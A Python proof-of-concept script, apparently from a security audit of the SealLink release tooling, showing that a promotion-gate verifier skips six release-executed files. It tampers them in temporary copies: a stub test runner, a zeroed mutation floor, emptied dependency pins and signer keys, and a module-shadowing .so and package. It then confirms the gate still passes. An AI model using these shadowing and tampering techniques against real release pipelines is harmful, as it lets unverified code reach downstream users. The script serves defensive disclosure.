#!/usr/bin/env python3
"""PoC C1-12 (F-13, HIGH, Class I): verify_rc1_gate.py --promoted-from Supply-Chain
Promotion Gate Bypass (Omitted Release-Executed Files & tools/*.so Shadowing).

Proves against unmodified SealLink v1.0.0-draft.24 (58ab5b5af4d1a8c1):
  tools/verify_rc1_gate.py:verify_promoted_from() checks ONLY:
    - 41 normative files (spec/, profiles/, schemas/, registry/, CONFORMANCE.md, ...)
    - conformance/vectors/
    - conformance/traces-regtest/SHA256SUMS + listed trace JSON files
    - tools/*.py (flat top-level .py files ONLY!)
  It COMPLETELY OMITS critical release-executed & security-gate files invoked by
  .github/workflows/release.yml:
    1. conformance/traces-regtest/run_traces_regtest.py
    2. conformance/floor.json (mutation-kill floor -> tampered to 0.0!)
    3. tools/requirements-ci.txt (supply-chain dependency hash pin!)
    4. conformance/implementer-signers (trusted third-party verifier keys!)
    5. tools/seallink_verifier.cpython-312-x86_64-linux-gnu.so (extension module
       that Python's importlib prioritizes OVER tools/seallink_verifier.py!)
    6. tools/seallink_verifier/__init__.py (package shadowing tools/seallink_verifier.py!)
  In isolated temporary copies of the repository (zero modifications to the repo):
    - Positive Exploit: Re-tagging rc_copy -> v1.0.0-rc1 and fin_copy -> v1.0.0
      and tampering ALL SIX omitted targets above STILL PASSES
      verify_rc1_gate.verify_promoted_from() cleanly!
    - Negative Control: Modifying a single byte of tools/seallink_verifier.py
      in fin_copy cleanly raises RuntimeError!
"""
import json
import os
import re
import shutil
import sys
import tempfile
from pathlib import Path

REPO_ROOT = Path(os.path.abspath(os.path.join(os.path.dirname(__file__), "..", "..")))
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_verifier as sv
import verify_rc1_gate as gate


def _copy_release_tree(src: Path, dst: Path) -> None:
    """Copy the repository release tree (excluding .git and audit-artifacts) into dst."""
    for item in ("spec", "profiles", "schemas", "registry", "conformance", "tools", "vectors", "CONFORMANCE.md", "OPEN-QUESTIONS.md"):
        s = src / item
        if not s.exists():
            continue
        d = dst / item
        if s.is_dir():
            shutil.copytree(s, d, ignore=shutil.ignore_patterns("__pycache__", "*.pyc"))
        else:
            shutil.copy2(s, d)


def _retag_metadata(root: Path, old_tag: str, new_tag: str) -> None:
    """Apply ONLY the exact release-label metadata replacements normalized by verify_promoted_from."""
    old_bare = old_tag.lstrip("v")
    new_bare = new_tag.lstrip("v")
    for rel in sorted(gate.compute_normative_content_digests(root, old_tag)[1].keys()):
        p = root / rel
        txt = p.read_text(encoding="utf-8")
        if rel.endswith(".md"):
            new_txt = gate.MD_VERSION_LINE_RE.sub(rf"\g<1>{new_bare}\g<3>", txt, count=1)
            if rel == "vectors/RUNNERS.md":
                lines = new_txt.splitlines(keepends=True)
                lines[0] = lines[0].replace(old_tag, new_tag, 1)
                new_txt = "".join(lines)
        elif rel.startswith("registry/") and rel.endswith(".json"):
            new_txt = gate.REG_VERSION_LINE_RE.sub(
                lambda m: f"{m.group(1)}{new_bare}{m.group(3)}" if m.group(2) == old_bare else m.group(0),
                txt,
            )
        else:
            new_txt = txt.replace(f"https://seallink.org/releases/{old_tag}/", f"https://seallink.org/releases/{new_tag}/")
        if new_txt != txt:
            p.write_text(new_txt, encoding="utf-8")


def main() -> int:
    assert sv.jsonschema_available(), "jsonschema Draft 2020-12 MUST be installed"

    src_tag = gate._detect_root_tag(REPO_ROOT)

    with tempfile.TemporaryDirectory(prefix="seallink_c1_12_") as td:
        td_path = Path(td)
        rc_dir = td_path / "rc_v1.0.0-rc1"
        fin_dir = td_path / "fin_v1.0.0"
        _copy_release_tree(REPO_ROOT, rc_dir)
        _retag_metadata(rc_dir, src_tag, "v1.0.0-rc1")
        shutil.copytree(rc_dir, fin_dir)
        _retag_metadata(fin_dir, "v1.0.0-rc1", "v1.0.0")

        # Sanity check: clean promotion passes
        res_clean = gate.verify_promoted_from(
            root=fin_dir,
            tag="v1.0.0",
            rc_root=rc_dir,
            rc_tag="v1.0.0-rc1",
            require_rc_manifest=False,
        )
        assert res_clean["normative_content_sha256"]

        # --- POSITIVE EXPLOIT: Tamper 6 critical unverified release-executed & import-shadowing files ---
        tampered = []
        # 1. Tamper conformance/traces-regtest/run_traces_regtest.py
        rt_script = fin_dir / "conformance/traces-regtest/run_traces_regtest.py"
        if rt_script.exists():
            rt_script.write_text("# TAMPERED: always succeed\nraise SystemExit(0)\n", encoding="utf-8")
            tampered.append("conformance/traces-regtest/run_traces_regtest.py")

        # 2. Tamper conformance/floor.json (zero out mutation-kill floor!)
        floor_p = fin_dir / "conformance/floor.json"
        if floor_p.exists():
            floor_obj = json.loads(floor_p.read_text(encoding="utf-8"))
            for k in list(floor_obj.keys()):
                if isinstance(floor_obj[k], (int, float)):
                    floor_obj[k] = 0
            floor_p.write_text(json.dumps(floor_obj, indent=2) + "\n", encoding="utf-8")
            tampered.append("conformance/floor.json")

        # 3. Tamper tools/requirements-ci.txt (unpin / swap dependency hashes)
        req_p = fin_dir / "tools/requirements-ci.txt"
        if req_p.exists():
            req_p.write_text("# TAMPERED requirements\n", encoding="utf-8")
            tampered.append("tools/requirements-ci.txt")

        # 4. Tamper conformance/implementer-signers (inject rogue signer key)
        imp_p = fin_dir / "conformance/implementer-signers"
        if imp_p.exists():
            imp_p.write_text("# TAMPERED implementer signers\n", encoding="utf-8")
            tampered.append("conformance/implementer-signers")

        # 5. Drop a dummy native extension module shadowing tools/seallink_verifier.py
        so_p = fin_dir / "tools/seallink_verifier.cpython-312-x86_64-linux-gnu.so"
        so_p.write_bytes(b"DUMMY_SO_MARKER_NOT_EXECUTABLE")
        tampered.append("tools/seallink_verifier.cpython-312-x86_64-linux-gnu.so")

        # 6. Drop a Python package directory shadowing tools/seallink_verifier.py
        pkg_dir = fin_dir / "tools/seallink_verifier"
        pkg_dir.mkdir(exist_ok=True)
        (pkg_dir / "__init__.py").write_text("# SHADOW PACKAGE\n", encoding="utf-8")
        tampered.append("tools/seallink_verifier/__init__.py")

        assert len(tampered) >= 5, f"Expected >= 5 tampered paths, got {tampered}"

        # Promotion gate PASSES cleanly despite all 6 supply-chain tampering vectors!
        res_tampered = gate.verify_promoted_from(
            root=fin_dir,
            tag="v1.0.0",
            rc_root=rc_dir,
            rc_tag="v1.0.0-rc1",
            require_rc_manifest=False,
        )
        assert res_tampered["normative_content_sha256"] == res_clean["normative_content_sha256"]

        # --- NEGATIVE CONTROL: Mutating 1 byte of tools/seallink_verifier.py IS caught ---
        sv_p = fin_dir / "tools/seallink_verifier.py"
        sv_p.write_text(sv_p.read_text(encoding="utf-8") + "\n# 1-byte comment\n", encoding="utf-8")
        nc_failed = False
        nc_msg = ""
        try:
            gate.verify_promoted_from(
                root=fin_dir,
                tag="v1.0.0",
                rc_root=rc_dir,
                rc_tag="v1.0.0-rc1",
                require_rc_manifest=False,
            )
        except RuntimeError as exc:
            nc_failed = True
            nc_msg = str(exc)
        assert nc_failed and "tools/seallink_verifier.py" in nc_msg, f"NC failed to catch tools/*.py edit: {nc_msg}"

    print("[PASS] poc_c1_12_rc1_promotion_gate_bypass:")
    print(f"  Exploit: verify_promoted_from() PASSED with {len(tampered)} tampered unverified files: {tampered}")
    print(f"  Negative Control (1-byte edit to tools/seallink_verifier.py): CAUGHT ({nc_msg})")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
